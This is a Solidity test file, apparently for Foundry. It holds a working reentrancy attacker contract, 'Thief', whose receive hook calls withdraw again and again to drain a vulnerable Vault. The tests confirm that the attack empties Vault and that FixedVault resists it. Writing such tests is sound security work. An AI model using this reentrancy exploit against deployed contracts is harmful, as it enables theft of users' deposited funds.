// SPDX-License-Identifier: Apache-2.0
pragma solidity ^0.8.20;

import {FixedVault, Vault} from "../src/Vault.sol";

contract Thief {
    Vault immutable vault;

    constructor(Vault target) {
        vault = target;
    }

    function steal() external payable {
        vault.deposit{value: msg.value}();
        vault.withdraw();
    }

    receive() external payable {
        if (msg.value > 0 && address(vault).balance >= msg.value) vault.withdraw();
    }
}

/// The test contract starts with ether of its own, and a saver's deposit comes
/// from it. No cheatcode sets a balance, a storage slot or a sender.
contract ReentrancyTest {
    uint256 constant SAVINGS = 10 ether;
    uint256 constant STAKE = 1 ether;

    function attack(Vault vault) private returns (Thief thief) {
        vault.deposit{value: SAVINGS}();
        thief = new Thief(vault);
        thief.steal{value: STAKE}();
    }

    function testDrainsTheVault() public {
        Vault vault = new Vault();
        Thief thief = attack(vault);
        require(address(vault).balance == 0, "the vault kept money");
        require(address(thief).balance == SAVINGS + STAKE, "the thief has not got all of it");
    }

    function testFixedVaultHolds() public {
        FixedVault vault = new FixedVault();
        vault.deposit{value: SAVINGS}();
        Thief thief = new Thief(vault);
        thief.steal{value: STAKE}();
        require(address(vault).balance == SAVINGS, "the vault lost money");
        require(address(thief).balance == STAKE, "the thief gained");
    }

    receive() external payable {}
}
